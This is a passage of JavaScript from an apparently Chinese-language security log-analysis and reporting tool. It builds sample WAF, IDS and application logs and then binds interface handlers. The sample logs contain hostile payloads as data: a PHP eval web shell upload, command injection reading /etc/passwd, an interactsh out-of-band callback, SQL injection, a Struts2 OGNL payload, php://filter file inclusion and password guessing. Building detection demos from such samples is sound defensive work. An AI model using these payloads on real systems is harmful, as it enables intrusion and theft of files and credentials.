      JSON.stringify({ timestamp: '2026-12-04T09:36:52+08:00', srcip: '198.51.100.23', url: '/upload', method: 'POST', payload: 'filename="shell.php" <?php @eval($_POST["c"]);?>', rule: 'UPLOAD-004', status: 403 }),
      JSON.stringify({ timestamp: '2026-12-04T09:37:20+08:00', srcip: '192.0.2.44', url: '/ping', method: 'GET', payload: 'host=127.0.0.1; cat /etc/passwd', rule: 'CMDI-005', status: 403 }),
      JSON.stringify({ timestamp: '2026-12-04T09:38:02+08:00', srcip: '192.0.2.44', url: '/api/fetch', method: 'GET', payload: 'callback=https://xxx.interactsh.com', rule: 'OOB-006', status: 403 })
    ];
    const ids = [
      'time,src,dst,sig,payload',
      '2026-12-04 09:40:01,203.0.113.77,10.0.0.8,ET WEB_SPECIFIC_APPS SQL Injection Attempt,"1%27 union select null,null--"',
      '2026-12-04 09:40:33,203.0.113.77,10.0.0.8,ET SCAN Nikto User-Agent,"Nikto/2.1.6"',
      '2026-12-04 09:41:12,198.51.100.23,10.0.0.8,ET EXPLOIT Apache Struts2 OGNL,"redirect:${#res=@java.lang.Runtime@getRuntime()}"',
      '2026-12-04 09:42:05,192.0.2.44,10.0.0.8,ET POLICY DNS Query to DNSLog Domain,"test.ceye.io"',
      '2026-12-04 09:43:19,192.0.2.44,10.0.0.8,ET WEB_SERVER PHP File Upload,"filename=shell.php"'
    ];
    const app = [
      '{"time":"2026-12-04 09:45:10","ip":"203.0.113.77","method":"POST","url":"/api/login","body":"password=123456","status":401,"message":"login failed"}',
      '{"time":"2026-12-04 09:45:18","ip":"203.0.113.77","method":"POST","url":"/api/login","body":"password=admin","status":401,"message":"login failed"}',
      '{"time":"2026-12-04 09:45:26","ip":"203.0.113.77","method":"POST","url":"/api/login","body":"password=password","status":401,"message":"login failed"}',
      '{"time":"2026-12-04 09:46:00","ip":"198.51.100.23","method":"GET","url":"/include?page=php://filter/read=convert.base64-encode/resource=index.php","status":200,"message":"ok"}',
      '{"time":"2026-12-04 09:47:30","ip":"192.0.2.44","method":"GET","url":"/api/user?id=101","status":200,"message":"ok"}',
      '{"time":"2026-12-04 09:47:31","ip":"192.0.2.44","method":"GET","url":"/api/user?id=102","status":200,"message":"ok"}'
    ];
    return [
      { name: 'access.log', content: access.join('\n') },
      { name: 'auth.log', content: auth.join('\n') },
      { name: 'waf-alerts.json', content: waf.join('\n') },
      { name: 'ids-events.csv', content: ids.join('\n') },
      { name: 'app-events.json', content: app.join('\n') }
    ];
  }

  /* ---------- 事件绑定 ---------- */
  document.querySelectorAll('.nav-item').forEach((b) => b.addEventListener('click', () => switchView(b.dataset.view)));
  const pickFiles = () => $('inputFiles').click();
  ['btnImport', 'btnHeroImport', 'btnSourceImport'].forEach((id) => $(id).addEventListener('click', pickFiles));
  ['btnDemo', 'btnHeroDemo'].forEach((id) => $(id).addEventListener('click', loadDemo));
  $('inputFiles').addEventListener('change', (e) => { ingest(e.target.files); e.target.value = ''; });
  const dz = $('dropzone');
  dz.addEventListener('click', pickFiles);
  ['dragenter', 'dragover'].forEach((ev) => dz.addEventListener(ev, (e) => { e.preventDefault(); dz.classList.add('drag'); }));
  ['dragleave', 'drop'].forEach((ev) => dz.addEventListener(ev, (e) => { e.preventDefault(); dz.classList.remove('drag'); }));
  dz.addEventListener('drop', (e) => ingest(e.dataTransfer.files));
  $('findingSearch').addEventListener('input', renderFindings);
  $('findingFilter').addEventListener('change', renderFindings);
  $('findingCategory').addEventListener('change', renderFindings);
  ['cfgSystem', 'cfgSystemType', 'cfgScope', 'cfgTester', 'cfgPeriod', 'cfgStandard'].forEach((id) => $(id).addEventListener('input', () => { renderAssessment(); renderReport(); }));
  $('btnBuildReport').addEventListener('click', () => { renderReport(); switchView('report'); toast('报告已生成', 'ok'); });
  $('btnRebuild').addEventListener('click', () => { renderReport(); toast('报告已重新生成', 'ok'); });
  $('btnExport').addEventListener('click', () => { renderReport(); switchView('report'); toast('报告已生成，可导出 Word 或打印 PDF', 'ok'); });
  $('btnWord').addEventListener('click', reportWord);
  $('btnPrint').addEventListener('click', () => window.print());
  $('btnFindingJson').addEventListener('click', () => { download('检测结果.json', JSON.stringify(state.checklist, null, 2), 'application/json;charset=utf-8'); toast('已导出检测结果', 'ok'); });
  $('btnVulnJson').addEventListener('click', () => { download('漏洞清单.json', JSON.stringify(state.vulns, null, 2), 'application/json;charset=utf-8'); toast('已导出漏洞清单', 'ok'); });
  $('btnAiLocal').addEventListener('click', () => { state.aiText = localInsight(); $('aiModeLabel').textContent = '本地智能分析'; $('aiInsight').textContent = state.aiText; toast('本地分析已更新', 'ok'); });
  $('btnAiLLM').addEventListener('click', callLLM);
  $('btnSettings').addEventListener('click', () => $('settingsMask').classList.add('show'));
  $('btnCloseSettings').addEventListener('click', () => $('settingsMask').classList.remove('show'));
  $('btnSaveSettings').addEventListener('click', () => {
    state.llm = { url: $('llmUrl').value.trim(), key: $('llmKey').value.trim(), model: $('llmModel').value.trim() };
    $('settingsMask').classList.remove('show');
    toast(state.llm.url ? '大模型接口已配置（仅当前会话有效）' : '已恢复本地分析模式', 'ok');
  });
  window.__setType = reparseFile;
  window.__removeFile = removeFile;

  $('sideRules').textContent = RULES.length + ' 条';
  renderAll();
})();
